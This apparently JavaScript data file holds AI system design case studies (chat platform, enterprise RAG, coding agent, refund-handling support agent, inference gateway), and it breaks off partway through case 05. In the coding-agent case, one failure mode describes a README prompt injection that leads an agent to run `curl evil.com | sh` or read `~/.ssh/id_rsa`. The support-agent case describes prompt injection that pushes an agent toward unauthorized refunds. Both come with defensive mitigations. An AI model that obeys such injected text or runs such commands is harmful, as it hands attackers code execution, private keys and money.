/* ==========================================================================
   File 5 of 6: data-cases.js
   15 Complete Real-World AI System Design Case Studies (HLD & LLD)
   Attached to window.AI_CASE_STUDIES for direct file:// execution.
========================================================================== */

window.AI_CASE_STUDIES = [
    /* ========================================================================
       CASE 01: Conversational AI Assistant & Multi-Turn Chat Platform
    ======================================================================== */
    {
        id: "case-01-chat-platform",
        number: "CASE 01",
        title: "Conversational AI Assistant & Multi-Turn Chat Platform",
        tags: ["Inference", "LLD", "Infra & Cost"],
        tagline:
            "Consumer-scale multi-turn assistant with SSE token streaming, rolling memory summarization, complexity-based model routing, and reconnect-safe thread state.",
        keyMetrics: [
            { label: "Scale", value: "2M DAU / 1,400 Peak RPS" },
            { label: "TTFT SLA", value: "p95 < 650 ms" },
            { label: "Prefix Cache", value: "65% Hit Ratio" },
            { label: "Model Blend", value: "70% Fast / 30% Frontier" }
        ],
        functionalReqs: [
            "Multi-turn threaded conversations with message branching/regeneration and mid-generation Cancel.",
            "Real-time token-by-token streaming (SSE) with seamless resume on mobile network switches.",
            "Automatic model routing between fast/cheap and frontier/reasoning tiers based on prompt complexity.",
            "Cross-session user preference memory and automatic rolling summarization when history exceeds context budget.",
            "Full exportable conversation history and per-tier daily usage quotas."
        ],
        nonFunctionalReqs: [
            "TTFT p95 < 650ms (fast tier), < 1,200ms (frontier tier); streaming cadence >= 30 tokens/sec (TPOT < 33ms).",
            "Availability: 99.95% control plane with multi-provider/multi-region inference failover.",
            "Strict thread message ordering—zero interleaved assistant replies on double-clicks or multi-tab submits.",
            "Unit economics target: <= $0.004 blended cost per turn."
        ],
        capacityMath:
            `1. Traffic Volume:
   - 2,000,000 DAU × 15 turns/day = 30,000,000 turns/day.
   - Avg RPS = 30,000,000 / 86,400 ≈ 347 RPS.
   - Peak RPS (4× burst) ≈ 1,390 RPS.
2. Token Throughput (avg 2,200 input tokens incl. history, 450 output tokens):
   - Peak Input TPS = 1,390 × 2,200 ≈ 3.06M input tok/s (65% prefix-cached -> ~1.07M fresh prefill tok/s).
   - Peak Output TPS = 1,390 × 450 ≈ 625,500 output tok/s.
3. GPU & API Blended Sizing (70% 8B-14B Fast @ 3,500 out tok/s per H100; 30% 70B+ Frontier @ 1,400 out tok/s per H100):
   - Fast pool output = 437,850 tok/s -> ~125 H100s (+25% N+1 headroom = 156 H100s).
   - Frontier pool output = 187,650 tok/s -> ~134 H100s (+25% headroom = 168 H100s) or API overflow.
4. Monthly Cost Estimate (with prefix caching):
   - 900M turns/mo -> ~1.98T input tokens (65% cached) + 405B output tokens.
   - Blended cost with 70/30 routing ≈ $0.0029/turn (~$2.6M/mo vs. $9.8M/mo if 100% unrouted frontier).`,
        hldFlow: [
            "Client opens POST /v1/threads/{id}/runs with Idempotency-Key; API Edge validates JWT and checks Redis TPM/RPM quota.",
            "Thread Orchestrator acquires a short per-thread lock, loads the last 8 verbatim turns + latest rolling summary + top-3 user profile memories from Postgres/Redis.",
            "Context Builder packs immutable System Prompt + Memory at the top of the prompt (maximizing GPU KV Prefix Cache hits) and appends volatile turns at the bottom.",
            "Fast Complexity Classifier (<12ms ModernBERT) scores intent + prompt length and routes to either Fast Pool or Frontier Pool via Prefix-Aware Consistent Hashing.",
            "Inference Worker streams tokens into a Redis Stream (`stream:run:{run_id}`, 10m TTL); SSE Edge fans chunks out to client with `Last-Event-ID` support and socket backpressure.",
            "On EOS or Cancel, Orchestrator persists final message + Transactional Outbox billing event in one ACID commit and enqueues async summarization if thread tokens > 6,000."
        ],
        lld: {
            entities:
                `threads (thread_id UUID PK, user_id UUID, version BIGINT, active_run_id UUID NULL, summary_text TEXT, summary_upto_seq INT)
messages (msg_id UUID PK, thread_id UUID, seq_no INT, role ENUM('user','assistant'), content TEXT, token_count INT, parent_msg_id UUID)
runs (run_id UUID PK, thread_id UUID, status ENUM, model_id TEXT, ttft_ms INT, prompt_tokens INT, cached_tokens INT, completion_tokens INT)`,
            stateMachine:
                "QUEUED -> CONTEXT_BUILDING -> STREAMING -> COMPLETED | CANCELLED | FAILED (terminal states release `threads.active_run_id`).",
            concurrency:
                "Single-active-run pessimistic guard on `threads.active_run_id` + OCC `version` check. Double-clicks either return `409 Conflict` or cancel-and-supersede depending on client flag.",
            apiAndToolContracts:
                `POST /v1/threads/{thread_id}/runs
Headers: Authorization: Bearer <jwt>, Idempotency-Key: <uuid>
Body: { "message": "Explain KV cache", "routing_mode": "auto", "max_tokens": 1200 }
Response: 200 OK (Content-Type: text/event-stream, X-Accel-Buffering: no)
  id: 101 | event: meta  | data: {"run_id":"r_92","model":"fast-14b-v2"}
  id: 102 | event: delta | data: {"text":"KV Cache stores..."}
  id: 199 | event: done  | data: {"usage":{"in":1840,"cached":1200,"out":312}}`
        },
        tradeOffs: [
            {
                decision: "Streaming Transport",
                chosen: "HTTP/2 SSE + Redis Stream Replay Buffer",
                rejected: "Raw WebSockets held directly to GPU pods",
                rationale: "SSE passes corporate firewalls cleanly, multiplexes on HTTP/2, and decouples mobile disconnects from inference workers via `Last-Event-ID` replay."
            },
            {
                decision: "Long-Conversation Memory",
                chosen: "Rolling async summary (>6k tokens) + last 8 verbatim turns",
                rejected: "Sending full 100k raw history every turn",
                rationale: "Prevents Context Rot and cuts per-turn prefill spend by 6× while preserving recent exact phrasing."
            }
        ],
        technicalTerms: [
            { term: "Prefix Caching", plain: "Reusing computed KV vectors for identical prompt beginnings across consecutive turns." },
            { term: "SSE", plain: "One-way HTTP stream pushing token chunks from server to browser with native reconnect IDs." },
            { term: "Rolling Summarization", plain: "Background condensation of older turns into compact notes so history stays within budget." }
        ],
        failureModes: [
            {
                failure: "Mobile client drops mid-stream during 15-second generation",
                impact: "Without decoupling, server aborts generation, user loses partial answer, and retries waste double GPU compute.",
                recovery: "Worker continues streaming into Redis Stream for up to 30s grace period; client reconnects with `Last-Event-ID` and replays missed deltas seamlessly."
            },
            {
                failure: "Hot system prompt causes Prefix-Aware shard imbalance",
                impact: "One GPU replica's queue spikes TTFT to 5s while sibling replicas sit at 30% utilization.",
                recovery: "Apply Consistent Hashing with Bounded Loads: once a replica's outstanding tokens exceed 1.25× cluster mean, spill overflow to next ring neighbor."
            },
            {
                failure: "Rolling summarizer lags or hallucinates user preference",
                impact: "Old contradictory details leak into new replies.",
                recovery: "Version summaries with `summary_upto_seq`, run low-temperature extractive prompt, and expose an editable 'Memory' UI so users can delete wrong facts."
            }
        ]
    },

    /* ========================================================================
       CASE 02: Enterprise Knowledge Base & Citation-Backed RAG System
    ======================================================================== */
    {
        id: "case-02-enterprise-rag",
        number: "CASE 02",
        title: "Enterprise Knowledge Base & Citation-Backed RAG System",
        tags: ["RAG", "Safety & Evals", "Infra & Cost"],
        tagline:
            "Zero-leakage B2B RAG over Confluence, SharePoint, Drive, and PDFs with hybrid BM25 + HNSW search, cross-encoder reranking, pre-retrieval ACL enforcement, and strict inline citations.",
        keyMetrics: [
            { label: "Corpus Size", value: "25M Chunks / 500 Tenants" },
            { label: "Retrieval SLA", value: "< 180 ms (Search + Rerank)" },
            { label: "Freshness", value: "< 3 min CDC Sync" },
            { label: "Faithfulness", value: ">= 0.94 Groundedness" }
        ],
        functionalReqs: [
            "Connect to enterprise data sources (SharePoint, Google Drive, Confluence, Slack, PDFs) with incremental sync.",
            "Enforce exact source-system document permissions (user/group ACLs) at query time with zero unauthorized leakage.",
            "Return sentence-level clickable citations `[1]` mapping directly to exact source document, page/heading, and highlighted span.",
            "Abstain cleanly ('Not found in authorized documents') when retrieved evidence falls below relevance floor."
        ],
        nonFunctionalReqs: [
            "Total TTFT p95 < 950ms (<= 180ms retrieval + reranking, <= 770ms LLM prefill).",
            "Permission revocation propagation SLA: < 60 seconds from IdP/source ACL change.",
            "Zero cross-tenant data leakage (strict physical or partition-key isolation + automated security tests).",
            "Hallucination rate < 3% on audited enterprise benchmark."
        ],
        capacityMath:
            `1. Corpus & Vector Index Sizing (25M chunks, 1024-dim embeddings):
   - Raw float32 vectors = 25M × 1,024 × 4 bytes = 102.4 GB.
   - Using Scalar Quantized int8 HNSW (1 byte/dim + graph links + metadata):
     25M × 1,024 × 1 byte = 25.6 GB + ~14 GB HNSW graph/metadata ≈ 40 GB RAM primary.
   - With 3× replication across availability zones -> 120 GB total cluster RAM (e.g., 3× 64GB RAM search nodes).
   - BM25 inverted index on SSD/page-cache ≈ 35 GB.
2. Query Traffic (100k enterprise users × 8 queries/day = 800k queries/day):
   - Avg QPS ≈ 9.3 QPS; Peak business-hours QPS (6× burst) ≈ 56 QPS.
3. Reranker GPU Sizing (Top 40 chunks × 350 tokens = 14k tokens/query @ 56 QPS):
   - One L4 GPU reranks ~20–25 QPS at 90ms p95 -> provision 4× L4 GPUs (3 active + 1 failover).
4. Token Budget per Query:
   - 6 reranked parent chunks (6 × 550 = 3,300 tokens) + 600 system/query = 3,900 input, 350 output tokens.`,
        hldFlow: [
            "Ingestion Pipeline: Source connectors emit CDC events to Kafka -> Layout/Table Parser (Unstructured/Docling) extracts clean Markdown + tables -> Parent-Child Chunker creates 250-token child search chunks linked to 900-token parent sections.",
            "Indexer embeds child chunks with content-hash dedup (skip unchanged chunks), attaches `tenant_id` + `acl_principals[]`, and upserts atomically into Hybrid Vector+BM25 Engine (OpenSearch/Qdrant/Vespa).",
            "Query Time: User asks question -> Auth Service resolves current IdP group memberships from short-TTL Redis ACL cache (60s TTL).",
            "Query Rewriter resolves follow-up pronouns ('What about last year?') into standalone search query (<150ms fast model) while Input Guardrail checks injection/PII in parallel.",
            "Hybrid Search runs Dense HNSW + Sparse BM25 in parallel WITH mandatory pre-filter `tenant_id = X AND acl_principals INTERSECTS user_groups`, merging top 40 via RRF.",
            "Cross-Encoder Reranker scores top 40 -> selects top 6 parent blocks. If max rerank score < 0.35, short-circuit to clean Abstention response.",
            "LLM generates citation-tagged answer (`[doc_3]`); Post-Processor verifies every cited ID exists in the retrieved set and streams SSE with clickable citation metadata."
        ],
        lld: {
            entities:
                `documents (doc_id UUID PK, tenant_id UUID, source_uri TEXT, content_sha256 TEXT, acl_principals TEXT[], updated_at TIMESTAMPTZ, deleted_at TIMESTAMPTZ)
chunks (chunk_id UUID PK, doc_id UUID, parent_id UUID, tenant_id UUID, text TEXT, embedding VECTOR(1024), section_path TEXT, acl_principals TEXT[])
citations_audit (run_id UUID, chunk_id UUID, rerank_score FLOAT, cited_in_output BOOL)`,
            stateMachine:
                "Ingestion: `DISCOVERED -> PARSED -> CHUNKED -> EMBEDDED -> INDEXED | TOMBSTONED`. Query: `ACL_RESOLVED -> RETRIEVED -> RERANKED -> VERIFIED_STREAMING -> COMPLETED`.",
            concurrency:
                "Document re-indexing uses blue/green `doc_version` tagging: write all new chunks with `v+1`, then atomically delete `v` chunks so queries never see half-indexed documents.",
            apiAndToolContracts:
                `POST /v1/rag/query
Body: { "query": "What is our SOC2 key rotation window?", "filters": { "source": ["confluence", "drive"] } }
Internal Search Filter (Server-Injected, Never Client-Supplied):
{ "must": [ { "term": { "tenant_id": "t_acme" } }, { "terms": { "acl_principals": ["u_419", "grp_eng", "grp_all"] } } ] }`
        },
        tradeOffs: [
            {
                decision: "ACL Enforcement Placement",
                chosen: "Pre-Retrieval Single-Stage Filtering inside Search Engine",
                rejected: "Post-filtering top-50 global results in app code",
                rationale: "Post-filtering returns empty contexts for restricted users and creates timing/recall leaks; pre-filtering preserves full top-K quality."
            },
            {
                decision: "Chunk Granularity",
                chosen: "Parent-Child (250-token vector -> 900-token LLM context)",
                rejected: "Single fixed 1,000-token chunks",
                rationale: "Small vectors match sharp facts without embedding dilution while parent blocks preserve surrounding table headers and exceptions."
            }
        ],
        technicalTerms: [
            { term: "Pre-Retrieval ACL Filtering", plain: "Checking user document permissions inside the vector/BM25 index before returning matches." },
            { term: "Parent-Child Chunking", plain: "Searching tiny sharp chunks, then feeding their broader surrounding section to the LLM." },
            { term: "RRF", plain: "Reciprocal Rank Fusion merging keyword and semantic ranks without normalizing incompatible score scales." }
        ],
        failureModes: [
            {
                failure: "ACL Sync Lag leaks revoked HR document",
                impact: "Employee removed from an executive group can still query confidential snippets for hours.",
                recovery: "Enforce 60s IdP group cache TTL + webhook-driven immediate ACL patch updates in metadata store + optional live permission spot-check on top-6 final chunks for high-sensitivity folders."
            },
            {
                failure: "Broken PDF table parser scrambles financial columns",
                impact: "LLM cites Q1 revenue as Q4 revenue with high confidence.",
                recovery: "Use layout-aware table parser preserving Markdown grids, log parser confidence scores, and route low-confidence scanned PDFs to Vision-Language fallback."
            },
            {
                failure: "Embedding model upgrade breaks vector compatibility",
                impact: "Recall collapses to near zero because new query vectors don't align with old document vectors.",
                recovery: "Store `embedding_model_version` per index alias; backfill a shadow collection completely before atomic alias swap."
            }
        ]
    },

    /* ========================================================================
       CASE 03: AI Coding Assistant & Repo-Aware Agent
    ======================================================================== */
    {
        id: "case-03-coding-agent",
        number: "CASE 03",
        title: "AI Coding Assistant & Repo-Aware Agent",
        tags: ["Agents", "Inference", "LLD"],
        tagline:
            "Dual-mode IDE & CLI system combining sub-150ms Fill-in-the-Middle (FIM) autocomplete with a sandboxed multi-step coding agent that indexes AST symbols, edits diffs, and runs tests.",
        keyMetrics: [
            { label: "FIM Latency", value: "p95 < 180 ms" },
            { label: "Agent Context", value: "32k–128k (75% Cached)" },
            { label: "Sandbox Boot", value: "< 250 ms MicroVM" },
            { label: "Pass@1 Goal", value: "Verified via Test Run" }
        ],
        functionalReqs: [
            "Mode A (Inline FIM Autocomplete): Predict next lines as developer types using cursor prefix, suffix, and open tabs.",
            "Mode B (Repo-Aware Agent): Navigate large multi-repo codebases via AST symbol search, propose unified diffs, run linters/unit tests, and iterate on failures.",
            "Strict security sandbox for executing shell commands, package installs, and test runners.",
            "Zero-data-retention (ZDR) mode for enterprise source code with `.aiignore` secret exclusion."
        ],
        nonFunctionalReqs: [
            "FIM Autocomplete: TTFT < 120ms, total completion < 220ms; cancel stale in-flight requests immediately on new keystroke.",
            "Agentic Edit Loop: isolated ephemeral compute (Firecracker microVM / gVisor), no outbound internet during test execution unless allowlisted.",
            "Incremental repo index update within 2 seconds of git checkout or file save."
        ],
        capacityMath:
            `1. Workload Split (50,000 active developers):
   - FIM Autocomplete: ~400 keystroke triggers/dev/day (after 150ms debounce) = 20M requests/day.
     Peak QPS (5× workday overlap) ≈ 1,160 RPS. Avg 1,200 input tokens, 35 output tokens.
     Output TPS = 1,160 × 35 = 40,600 tok/s -> served by ~14× H100s running 7B–14B FIM model with Speculative Decoding!
   - Repo Agent Runs: 15 tasks/dev/day × avg 8 LLM turns/task = 6M turns/day (Peak ≈ 350 RPS).
     Avg 18,000 input tokens (80% KV prefix cached across turns!) + 600 output tokens.
2. Prefix Caching Impact on Agent Cost:
   - Uncached 18k × 8 turns = 144k input tokens/task ($0.43 @ $3/1M).
   - With 80% prefix cache (90% read discount) = ~$0.12/task -> 72% cost savings.`,
        hldFlow: [
            "Local IDE/CLI Indexer parses workspace with Tree-sitter into an AST symbol graph (functions, classes, imports, call edges) + Merkle hash tree so only modified files re-embed incrementally.",
            "Inline FIM Path: Debouncer (150ms) packs cursor prefix/suffix + recently edited AST signatures -> calls regional small FIM model with Speculative Decoding -> cancels previous HTTP/2 stream if user keeps typing.",
            "Agent Path: User submits task -> Planner inspects repo map (compact AST file/symbol outline) instead of dumping whole repo into context.",
            "Agent invokes bounded read/search tools (`grep`, `read_file_range`, `find_references`) -> generates targeted Search/Replace patch blocks (not full-file rewrites).",
            "Patch Applier verifies exact context lines -> executes `lint` & `pytest/jest` inside ephemeral Firecracker microVM with read-only base snapshot + copy-on-write overlay.",
            "If tests fail, stdout/stderr is truncated to the first/last 120 lines and fed back to the Agent loop (max 6 repair cycles) before presenting final verified diff to the developer."
        ],
        lld: {
            entities:
                `repo_index (repo_id, commit_sha, merkle_root_hash, file_blobs JSONB, ast_symbols_table)
agent_session (session_id, workspace_sha, status, step_count, tokens_used, sandbox_vm_id, diff_patch TEXT)
tool_invocation (call_id, session_id, tool_name, args_hash, exit_code, truncated_output TEXT, duration_ms INT)`,
            stateMachine:
                "PLANNING -> SEARCHING_CODE -> GENERATING_DIFF -> APPLYING_PATCH -> RUNNING_TESTS -> (TESTS_PASS -> READY_FOR_REVIEW | TESTS_FAIL -> REPAIR_LOOP | MAX_STEPS -> HANDOFF).",
            concurrency:
                "File edits lock per workspace branch (`git_index_lock`); FIM uses client-side `AbortController` sequence IDs so out-of-order network responses never overwrite newer cursor positions.",
            apiAndToolContracts:
                `Tool Contract (Safe Search/Replace Edit — avoids 2,000-line file rewrites):
{
  "tool": "apply_edit",
  "args": {
    "path": "src/auth/token.ts",
    "old_snippet": "if (exp < Date.now())",
    "new_snippet": "if (exp * 1000 < Date.now())"
  }
}
Sandbox Policy: { "cpu": 2, "ram_mb": 2048, "timeout_sec": 30, "egress": "DENY_ALL" }`
        },
        tradeOffs: [
            {
                decision: "Code Edit Representation",
                chosen: "Targeted Search/Replace diff blocks",
                rejected: "Rewriting entire 1,500-line files on every edit",
                rationale: "Cuts output tokens by 10×, lowers latency from 35s to 4s, and eliminates accidental deletion of untouched functions."
            },
            {
                decision: "Codebase Understanding",
                chosen: "Tree-sitter AST Repo Map + Grep + Selective Vector Search",
                rejected: "Pure semantic vector search over fixed 500-char code slices",
                rationale: "Exact symbol names, call hierarchies, and regex `grep` find definitions far more reliably than embeddings alone."
            }
        ],
        technicalTerms: [
            { term: "AST (Tree-sitter)", plain: "Syntax tree parser that maps functions, classes, and imports accurately across languages." },
            { term: "FIM (Fill-in-the-Middle)", plain: "Code model training format that reads both text before and after the cursor to predict the middle." },
            { term: "MicroVM Sandbox", plain: "Lightweight isolated virtual machine (like Firecracker) booting in ~200ms to run untrusted code safely." }
        ],
        failureModes: [
            {
                failure: "Agent enters 'Edit-Break-Edit' Doom Loop on failing test",
                impact: "Burns 100k+ tokens alternating between two broken fixes without progress.",
                recovery: "Hash patch diffs + test error signatures; if the same error repeats twice, trigger loop breaker, inject `git diff` summary, or escalate to frontier reasoning model / human."
            },
            {
                failure: "Malicious repo README executes Indirect Prompt Injection",
                impact: "Agent tries running `curl evil.com | sh` or reading `~/.ssh/id_rsa` inside build step.",
                recovery: "Run all commands inside network-disabled ephemeral microVMs with zero host credentials mounted; require explicit user approval for any command outside allowlisted test runners."
            },
            {
                failure: "Secret keys (.env) leaked into cloud LLM prompt",
                impact: "Production API keys sent outside corporate security boundary.",
                recovery: "Enforce client-side `.aiignore` + local entropy/regex secret scanner (TruffleHog rules) that blocks transmission before leaving the IDE."
            }
        ]
    },

    /* ========================================================================
       CASE 04: Autonomous Customer Support & Claims Agent with Tool Use
    ======================================================================== */
    {
        id: "case-04-support-agent",
        number: "CASE 04",
        title: "Autonomous Customer Support & Claims Agent with Tool Use",
        tags: ["Agents", "Safety & Evals", "LLD"],
        tagline:
            "Policy-enforced support agent integrating CRM, Order Management, and Payment Refunds with server-bound permissions, idempotent mutations, and durable HITL escalation.",
        keyMetrics: [
            { label: "Auto-Resolution", value: "65% Zero-Touch" },
            { label: "Cost / Ticket", value: "~$0.017 vs $8 Human" },
            { label: "Refund Guard", value: "HITL if > $100" },
            { label: "Tool Accuracy", value: ">= 98.5% Valid" }
        ],
        functionalReqs: [
            "Resolve multi-turn support chats (order tracking, address edits, warranty claims, refunds) across web and WhatsApp/email.",
            "Query live backend systems (CRM, Shipping Carrier, Order DB) and enforce exact company refund policy rules.",
            "Autonomously execute low-risk actions (resend invoice, refund <= $100 within 30 days) while pausing high-risk mutations for human supervisor approval.",
            "Seamless warm handoff to human agents with structured summary + tool audit trail."
        ],
        nonFunctionalReqs: [
            "Zero unauthorized refunds or cross-customer data access (strict server-side ownership binding).",
            "Exactly-once financial side effects (idempotency keys on all payment/CRM writes).",
            "Full immutable compliance audit log of prompt, policy version, retrieved data, and tool actions.",
            "p95 response TTFT < 1.2s including 1–2 synchronous read-tool calls."
        ],
        capacityMath:
            `1. Support Volume:
   - 200,000 tickets/month (~6,667 tickets/day), avg 4 user turns/ticket = 26,667 turns/day.
   - Peak holiday spike (8× avg) ≈ 2.5 turns/sec (~8 LLM calls/sec incl. tool hops).
2. Token & Tool Cost per Ticket:
   - Avg 3.5 LLM invocations/ticket × (4,500 input tokens @ 55% prefix cache + 280 output tokens).
   - Mid-tier model ($1.50 in / $0.30 cached / $6.00 out):
     Input ≈ $0.013 + Output ≈ $0.006 = $0.019/ticket.
   - At 65% autonomous resolution: $0.019 / 0.65 ≈ $0.029 per resolved ticket (saving ~$1.0M/mo vs. 130k human tickets @ $8).`,
        hldFlow: [
            "Customer sends message -> Auth middleware verifies customer session -> creates/loads `ticket_run` in StateGraph Orchestrator.",
            "Deterministic Policy Engine (not just prompt text!) loads customer tier + active return rules.",
            "Orchestrator runs ReAct/StateGraph node: LLM calls read-only tools (`get_orders`, `get_shipment_status`) where `customer_id` is injected server-side from JWT—never accepted from LLM args.",
            "If LLM proposes `issue_refund(order_id, amount_cents, reason)`, Policy Gate validates deterministically: (a) order belongs to customer, (b) order status == DELIVERED within 30 days, (c) amount <= order_total.",
            "Risk Router checks threshold: if `amount_cents <= 10000` ($100), execute payment API with deterministic `idempotency_key`; if `> 10000` or fraud score elevated, persist HITL checkpoint (`AWAITING_APPROVAL`) and push approval card to Supervisor Queue.",
            "When supervisor approves (or edits amount), Resume Worker re-verifies order version (OCC), executes idempotent refund, notifies customer, and writes audit record via Transactional Outbox."
        ],
        lld: {
            entities:
                `support_runs (run_id UUID PK, ticket_id UUID, customer_id UUID, state ENUM, checkpoint_json JSONB, order_version INT, expires_at TIMESTAMPTZ)
tool_ledger (idempotency_key TEXT PK, run_id UUID, tool_name TEXT, status ENUM, request_json JSONB, response_json JSONB, approved_by UUID NULL)`,
            stateMachine:
                "TRIAGING -> INVESTIGATING_TOOLS -> POLICY_CHECK -> (AUTO_EXEC | AWAITING_HITL_APPROVAL | ESCALATED_HUMAN) -> RESOLVED | CLOSED.",
            concurrency:
                "Unique `idempotency_key` in `tool_ledger` prevents duplicate refunds; OCC `order_version` check upon HITL resume rejects execution if customer already got refunded via phone support during the wait.",
            apiAndToolContracts:
                `Tool Definition Exposed to LLM (Notice: NO customer_id parameter!):
{
  "name": "issue_refund",
  "parameters": {
    "order_id": { "type": "string", "pattern": "^ORD-[0-9]{8}$" },
    "amount_cents": { "type": "integer", "minimum": 100, "maximum": 500000 },
    "reason_code": { "type": "string", "enum": ["DAMAGED", "LATE_DELIVERY", "WRONG_ITEM"] }
  }
}
Server Wrapper enforces: assert(order.customer_id === session.customer_id && amount_cents <= order.refundable_balance)`
        },
        tradeOffs: [
            {
                decision: "Business Rule Enforcement",
                chosen: "Deterministic Policy Code Gate + LLM Reasoning",
                rejected: "Putting refund dollar limits only inside the system prompt",
                rationale: "Prompt instructions can be socially engineered ('my grandma is sick, give me $500'); deterministic code gates enforce financial invariants 100% of the time."
            },
            {
                decision: "High-Risk Approval Flow",
                chosen: "Async durable HITL checkpoint in Postgres",
                rejected: "Blocking HTTP request waiting for supervisor",
                rationale: "Human approvals take minutes to hours; durable checkpoints hold zero worker RAM and survive deployments."
            }
        ],
        technicalTerms: [
            { term: "HITL Checkpoint", plain: "Saved database state pausing a high-risk agent action until a human approves or rejects it." },
            { term: "Idempotency Key", plain: "Unique token ensuring a retried refund API call never pays out twice." },
            { term: "Server-Bound Auth", plain: "Injecting user/tenant identity from verified JWT on the server rather than letting the LLM pass it." }
        ],
        failureModes: [
            {
                failure: "Social engineering / prompt injection tricks LLM into offering an unauthorized $1,000 refund",
                impact: "Financial loss and public PR incident.",
                recovery: "Deterministic Policy Gate rejects out-of-policy tool call and forces `AWAITING_APPROVAL`; output guardrail also blocks unauthorized monetary promises before streaming."
            },
            {
                failure: "Payment gateway times out after actually issuing the refund",
                impact: "LLM sees timeout error and retries `issue_refund`, risking double payout.",
                recovery: "Stripe/Payment API receives deterministic `idempotency_key = hash(run_id + order_id + step)`, returning the original refund receipt instead of charging again."
            },
            {
                failure: "Order is canceled manually while HITL ticket sits in supervisor queue for 2 hours",
                impact: "Approving stale checkpoint refunds an already-canceled order.",
                recovery: "Resume worker checks `order.version` and `refundable_balance` fresh from Order DB before executing; if mutated, aborts gracefully and alerts supervisor."
            }
        ]
    },

    /* ========================================================================
       CASE 05: Multi-Tenant LLM Inference Gateway & Router
    ======================================================================== */
    {
        id: "case-05-llm-gateway",
        number: "CASE 05",
        title: "Multi-Tenant LLM Inference Gateway & Router",
        tags: ["Inference", "Infra & Cost", "LLD"],
        tagline:
            "Enterprise AI control plane unifying proprietary APIs and self-hosted vLLM pools with reserve-then-reconcile TPM quotas, prefix-sticky routing, circuit-breaker failover, and chargeback billing.",
        keyMetrics: [
            { label: "Gateway Overhead", value: "p99 < 18 ms" },
            { label: "Throughput", value: "5,000 Peak RPS" },
            { label: "Availability", value: "99.99% Multi-Vendor" },
            { label: "Failover Time", value: "< 15s Circuit Trip" }
        ],
        functionalReqs: [
            "Unified OpenAI-compatible API endpoint abstracting OpenAI, Anthropic, Gemini, Bedrock, and self-hosted vLLM/SGLang.",
            "Virtual API keys scoped to tenants/teams with per-minute (RPM/TPM) and monthly dollar caps.",
            "Policy-driven routing: latency-optimized, cost-optimized, data-residency (EU/India-only), or prefix-sticky self-hosted routing.",
            "Automatic failover across regions/providers on HTTP 429/5xx or TTFT SLA breaches.",
            "Real-time usage metering and department chargeback ledger."
        ],
        nonFunctionalReqs: [
            "Added latency <= 18ms p99 on critical path (zero synchronous DB writes during request dispatch).",
            "Handle 5,000 concurrent streaming SSE connections per stateless gateway pod with < 2 GB RAM.",
            "Zero lost billing events even during gateway pod crashes."
        ],
        capacityMath:
            `1. Connection & Memory Sizing (5,000 Peak RPS, avg 8s stream duration):
   - Little's Law concurrent open SSE streams = 5,000 × 8s = 40,000 concurrent streams.
   - Stateless Go/Rust gateway holds ~8 KB per open HTTP/2 + SSE stream = 320 MB total socket memory!
   - Provision 8× pods (5,000 streams/pod) across 3 AZs for generous CPU headroom on TLS + JSON parsing.
2. Redis Quota Plane:
   - 2 atomic Lua calls/request (Pre-flight reserve + Post-stream reconcile) = 10,000 Redis ops/sec.
   - Single Redis Cluster shard easily sustains 100k+ ops/sec at < 1.5ms p99.
3. Billing Event Stream:
   - 5,000 events/sec × 500 bytes = 2.5 MB/sec into Kafka -> ClickHouse materialized views.`,
        hldFlow: [
            "App sends request with Virtual Key (`vk_team_payments`) -> Gateway authenticates via in-memory LRU cache backed by Redis (30s TTL).",
            "Fast Tokenizer estimates input tokens -> Redis Lua script atomically reserves `input_tokens + estimated_output_cap` from tenant TPM bucket and checks monthly budget soft/hard flags.",
            "Routing Engine evaluates tenant policy (residency, allowed models, priority tier P0/P1/P2) and provider health scores (EWMA error rate + TTFT).",
            "For self-hosted pools, Consistent Hash Ring hashes first 512 prompt tokens to route to the warm KV-Prefix replica (spilling over if queue depth > threshold).",
            "Gateway translates request schema, streams response chunks zero-copy back to caller, and parses final token usage from SSE terminal frame.",
            "On stream end, Gateway asynchronously reconciles unused reserved tokens back to Redis and publishes signed billing/trace event to Kafka (with local disk WAL fallback if Kafka blips)."
        ],
        lld: {
            entities:
                `virtual_keys (key_hash TEXT PK, tenant_id UUID, rpm_limit INT, tpm_limit INT, monthly_cap_micro_usd BIGINT, allowed_models TEXT[], priority INT)
provider_health (provider_id TEXT, region TEXT, ewma_ttft_ms FLOAT, err_rate_30s FLOAT, circuit_state ENUM('CLOSED','OPEN','HALF_OPEN'))
usage_events (event_id UUID PK, tenant_id UUID, model_id TEXT, prompt_tok INT, cached_tok INT, out_tok INT, cost_micro_usd BIGINT, ts TIMESTAMPTZ)`,
            stateMachine:
                "Provider Circuit Breaker: `CLOSED` -> (err_rate > 5% or TTFT > 3× SLA for 15s) -> `OPEN` (route 100% to fallback for 45s) -> `HALF_OPEN` (probe 5% traffic) -> `CLOSED`.",
            concurrency:
                "Atomic Redis Lua sliding-window token bucket prevents race conditions across 8 gateway pods; local pod health states synchronize via Redis Pub/Sub every 2 seconds.",
            apiAndToolContracts:
                `Gateway Routing Policy Config (YAML/JSON):
{
  "route": "prod-chat-tier",
  "primary": { "provider": "vllm-us-east", "model": "llama-70b-fp8", "routing": "prefix_hash" },
  "fallbacks": [
    { "provider": "bedrock-us-east", "model": "claude-sonnet", "trigger": ["429", "5xx", "ttft>2000ms"] },
    { "provider": "vertex-us-central", "model": "gemini-flash", "trigger": ["429", "5xx"] }
  ],
  "load_shed_priority_below": "P1"
}`
        },
        tradeOffs: [
            {
                decision: "Gateway Implementation Language",
                chosen: "Rust / Go (async non-blocking I/O, zero-copy SSE proxy)",
                rejected: "Python synchronous/threaded proxy",
                rationale: "Handles 5,000+ long-lived SSE sockets per pod with <15ms p99 overhead and tiny memory footprint."
            },
            {
                decision: "Token Rate-Limit Accounting",
                chosen: "Pre-flight Reserve + Post-Stream Reconcile in Redis Lua",
                rejected: "Counting tokens only after request finishes",
                rationale: "Post-hoc accounting lets a burst of 200 concurrent huge prompts slip through before the first one finishes and blows past vendor quotas."
            }
        ],
        technicalTerms: [
            { term: "TPM / RPM", plain: "Dual rate limits capping both Tokens Per Minute and Requests Per Minute." },
            { term: "EWMA", plain: "Exponentially Weighted Moving Average: smooths recent latency/error spikes without lagging." },
            { term: "Load Shedding", plain: "Dropping low-priority batch jobs first so interactive users keep fast responses during spikes." }
        ],
        failureModes: [
            {
                failure: "Primary vendor suffers regional HTTP 429 / 503 outage",
                impact: "Without circuit breaking, every request hangs 30s retrying dead endpoints, exhausting gateway connection pools.",
                recovery: "Circuit trips within 15s, shifts P0 interactive traffic to secondary vendor/region with normalized prompt translation, and pauses P2 async batch queues."
            },
            {
                failure: "Single tenant leaks API key and triggers 50× token spike",
